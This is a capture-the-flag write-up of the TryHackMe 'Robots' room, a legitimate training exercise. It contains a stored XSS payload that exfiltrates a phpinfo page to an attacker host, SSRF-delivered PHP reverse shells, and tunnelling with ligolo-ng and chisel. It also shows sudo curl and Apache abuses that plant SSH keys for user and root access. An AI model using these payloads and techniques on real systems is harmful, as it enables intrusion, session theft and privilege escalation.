# Robots — TryHackMe Writeup

## Overview

This room involved a full attack chain combining:

- web enumeration
- stored XSS
- session hijacking
- SSRF-assisted code execution
- Docker/internal network pivoting
- MySQL access through tunneling
- lateral movement via SSH
- Linux privilege escalation through misconfigured `sudo`

---

## Skills Demonstrated

- **Reconnaissance**
- **Web Enumeration**
- **Stored XSS**
- **Session Hijacking**
- **SSRF Abuse**
- **Reverse Shell**
- **Internal Network Pivoting**
- **MySQL Enumeration**
- **Password Cracking**
- **Credential Reuse**
- **Lateral Movement**
- **Linux Privilege Escalation**

---

## Tools Used

- `nmap`
- `ffuf`
- `netcat`
- `python3 -m http.server`
- `ligolo-ng`
- `chisel`
- `mysql`
- `hashcat`
- `ssh`
- `curl`

---

## Recon

To access the target from my own machine, I first added the target IP and hostname to `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

Then I started with an Nmap scan:

```bash
nmap -sV -sC <IP> -T4
```

The scan revealed the following relevant services:

- **Port 22**: SSH
- **Port 80**: Web server
- **Port 9000**: Web server

During enumeration, I also found a `robots.txt` file containing the following interesting paths:

```txt
/harming/humans
/ignoring/human/orders
/harm/to/self
```

When visiting the web services:

- Port **80** returned **403 Forbidden** on the main page
- Port **9000** showed the default **Apache2** page

I then visited the paths listed in `robots.txt`:

- `/harming/humans` → Forbidden
- `/ignoring/human/orders` → Forbidden
- `/harm/to/self` → accessible

The `/harm/to/self` path exposed a **Recruitment campaign** page with two links:

- a **registration** page
- a **login** page

On the registration page, the application reveals how passwords are generated:

```txt
md5(username+ddmm)
```

Where:

- `dd` = current day
- `mm` = current month

For example, if the username is `bob` and the date is `11/11`, the password source string becomes:

```txt
bob1111
```

This can be hashed with:

```bash
echo -n 'bob1111' | md5sum
```

Which returns:

```txt
c87f385f978e980280639be20429a692
```

After registering and logging in with the newly created user, I noticed a **Server info** link in the top-left corner. This page exposed PHP information that became useful later.

Next, I performed directory and file fuzzing inside `/harm/to/self` using `ffuf`:

```bash
ffuf -u http://robots.thm/harm/to/self/FUZZ -w <wordlist> -e .php -t 100
```

This revealed several entries, including an `admin.php` page. However, access to it required authorization.

---

## Gaining Admin Access

At this stage, I noticed that the username appears to be reflected in a page viewed by the administrator. This suggested a possible **stored XSS** vector.

I registered a new user with the following payload as the username:

```html
<img src="http://<MY_IP_VPN>:<PORT>/user">
```

Then I started a listener:

```bash
nc -lvnp <PORT>
```

This confirmed that the administrator’s browser was reaching out to my machine.

Next, I attempted to steal the session cookie with:

```html
<img src="http://<MY_IP_VPN>:<PORT>/?cookie=" + document.cookie>
```

However, this did not work. After checking the browser storage, I found that the cookie had the **HttpOnly** flag set.

Because of that, `document.cookie` could not access the session token directly.

To work around this limitation, I abused the previously discovered `server_info.php` page and used JavaScript to fetch its contents, then exfiltrate them in Base64:

```html
<script>
fetch('/harm/to/self/server_info.php')
  .then(response => response.text())
  .then(data => fetch('http://<MY_IP_VPN>:<PORT>/?data=' + btoa(data)));
</script>
```

After receiving the response, I decoded the Base64 content and searched for `HTTP_COOKIE`, which revealed the administrator’s cookie value through the PHP info output.

I then replaced my own cookie with the administrator’s cookie using a browser extension such as **Cookie-Editor**, refreshed the page, and confirmed that I was now authenticated as **admin**.

This allowed me to access `admin.php`.

---

## RCE as `www-data`

Inside `admin.php`, I found a feature that allowed URL testing. This indicated a potential **SSRF** vulnerability.

I first supplied my own server address:

```txt
http://<MY_IP_VPN>:<PORT>
```

Then I tested whether I could get the server to request a PHP file from my machine.

To serve files locally, I used:

```bash
python3 -m http.server <PORT>
```

I then hosted a PHP payload and supplied its URL to the vulnerable functionality:

```txt
http://<MY_IP_VPN>:<PORT>/PHPFILE.php
```

Finally, I used a PHP reverse shell and set up a listener on my machine. Once the target requested the payload, I obtained a shell as `www-data`.

---

## Internal Enumeration

Once I had a shell as `www-data`, I searched the web application files and found database credentials in `config.php` under:

```txt
/var/www/html/harm/to/self
```

At first, there was no database service accessible locally on the target. The environment also had very few available tools and binaries. Still, the credentials looked valuable.

### Docker / Internal Network Discovery

In the root directory, I found a `.dockerenv` file, which suggested that the shell was running inside a Docker container.

The `/etc/hosts` file and the network setup also indicated that other Docker containers might be reachable on the internal subnet:

```txt
172.18.0.0/24
```

This made it likely that the database was running on another internal container.

---

## Pivoting with Ligolo-ng

> [!note]
> This step is not strictly necessary to solve the room, since it can be skipped in favor of Chisel, but it is useful for understanding how ligolo-ng can expose an internal network to the attacker machine.

For the next phase, I used **ligolo-ng** to relay traffic between the compromised container and my attacker machine, making the internal Docker network accessible from my host.

> **Ligolo-ng** is a lightweight tunneling tool that allows a reverse TCP/TLS connection to expose internal network access through a **TUN interface**, without requiring SOCKS.

First, I created a TUN interface called `ligolo` and added routes for the relevant networks:

```bash
sudo ip tuntap add user 0xb0b mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 240.0.0.1 dev ligolo
sudo ip route add 172.18.0.0/24 dev ligolo
```

Next, I downloaded the latest `ligolo-ng` release. On the attacker machine, I started the proxy:

```bash
./proxy -selfcert
```

On the target machine, I executed the agent to connect back to my proxy:

```bash
./agent -connect <MY_IP_VPN>:<PORT> --ignore-cert
```

Once the agent connected, I selected the session and started it from the Ligolo proxy console.

After that, I was able to scan the internal Docker subnet and found the following reachable hosts:

- `172.18.0.1`
- `172.18.0.2`
- `172.18.0.3`

The MySQL service was running on `172.18.0.2`.

I then tried to connect with the database credentials:

```bash
mysql -h 172.18.0.2 -u robots -p
```

However, in my case, the connection through ligolo-ng did not work reliably enough for MySQL interaction.

---

## Pivoting with Chisel

To confirm the internal hostname, I used:

```bash
getent hosts <servername>
```

Since I had already identified the MySQL server on `172.18.0.2` but had trouble interacting with it through Ligolo, I switched to **Chisel** for reverse port forwarding.

On my attacker machine, I started the Chisel server:

```bash
./chisel server --reverse --port <PORT>
```

Then I downloaded the Chisel binary on the target:

```bash
curl http://<MY_IP_VPN>:<PORT>/chisel -o chisel
chmod +x chisel
```

Next, I started the Chisel client on the target to forward the remote MySQL port back to my local machine:

```bash
./chisel client <MY_IP_VPN>:<PORT> R:3306:172.18.0.2:3306
```

This allowed me to access the remote MySQL service locally through `127.0.0.1:3306`:

```bash
mysql -h 127.0.0.1 -u robots -p
```

Inside the database, I found a **web** database with a users table containing usernames and password hashes. One of those users was `rgiskard`.

I also noticed that the password hash stored in the database did not match the direct password format used during user registration. The stored entries were hashed again.

To recover the password, I used Hashcat:

```bash
hashcat -a 3 -m 0 <password_hash_from_db> rgiskard?d?d?d?d --show
```

This revealed the password:

```txt
rgiskard2209
```

I then tested SSH access:

```bash
ssh rgiskard@robots.thm
```

This worked, giving me a shell as `rgiskard`.

---

## Lateral Movement to `dolivaw`

After logging in as `rgiskard`, I listed the contents of `/home` and found another user:

```txt
dolivaw
```

Trying to access that directory directly resulted in a permission error.

I then checked the sudo privileges:

```bash
sudo -l
```

This showed that `rgiskard` could execute the following command as `dolivaw` without a password:

```txt
/usr/bin/curl 127.0.0.1/*
```

This can be abused to write files as `dolivaw`.

For example:

```bash
sudo -u dolivaw curl 127.0.0.1/ -o /tmp/b file:///tmp/test -o /home/dolivaw/test
```

A more useful approach is to place our SSH public key into `dolivaw`’s `authorized_keys` file.

First, I generated an SSH key pair:

```bash
ssh-keygen -t ed25519 -f dolivaw_rsa
```

Then I displayed the public key:

```bash
cat dolivaw_rsa.pub
```

Next, I hosted the public key on my local HTTP server and used the allowed `curl` command to fetch it and write it into `dolivaw`’s SSH directory:

```bash
sudo -u dolivaw /usr/bin/curl 127.0.0.1/ http://<MY_IP_VPN>:<PORT>/dolivaw_rsa.pub -o /tmp/a -o /home/dolivaw/.ssh/authorized_keys
```

After that, I could log in as `dolivaw`:

```bash
ssh dolivaw@robots.thm -i dolivaw_rsa
```

Once inside, I was able to read the first flag from `user.txt`.

---

## Privilege Escalation to `root`

As `dolivaw`, I checked the sudo permissions again:

```bash
sudo -l
```

This showed that `dolivaw` could execute `/usr/sbin/apache2` as `root` without a password.

Looking at **GTFOBins**, there are multiple ways to abuse this. One option is using Apache to read arbitrary files:

```bash
apache2 -C 'Define APACHE_RUN_DIR /' -C 'Include /root/root.txt'
```

Another option is to abuse Apache logging to write an SSH public key into `/root/.ssh/authorized_keys`, which is the method I used.

I prepared a custom Apache configuration file:

```apache
ServerRoot "/tmp/myapache"
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
Listen *:7777
ErrorLog /tmp/myapache/error.log
LogFormat "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExamplePublicKeyHere attacker@kali" asdf
CustomLog /root/.ssh/authorized_keys asdf
```

Then I started Apache as root with that configuration:

```bash
sudo apache2 -f /tmp/myapache/apache2.conf -k start
```

Finally, I triggered a request:

```bash
curl localhost:7777
```

This caused Apache to write the SSH public key into `/root/.ssh/authorized_keys`.

I then reused the matching private key to SSH in as `root`:

```bash
ssh root@robots.thm -i <private_key>
```

From there, I could read the final flag at:

```txt
/root/root.txt
```

---

## Key Takeaways

This room was a good exercise in chaining multiple weaknesses together rather than relying on a single issue. The most important takeaways were:

- `robots.txt` can reveal useful attack surface during early enumeration
- weak and predictable password generation can quickly lead to initial footholds
- `HttpOnly` blocks direct cookie theft through JavaScript, but indirect exposure may still be possible
- internal Docker networks often contain additional services worth enumerating
- tunneling tools such as **Ligolo-ng** and **Chisel** are extremely useful during post-exploitation
- overly permissive `sudo` rules can lead to straightforward lateral movement or privilege escalation

---

## Final Thoughts

This was a very enjoyable room with a good mix of:

- web exploitation
- internal pivoting
- credential abuse
- Linux privilege escalation

It was especially useful for practicing how small findings can be chained together into full system compromise.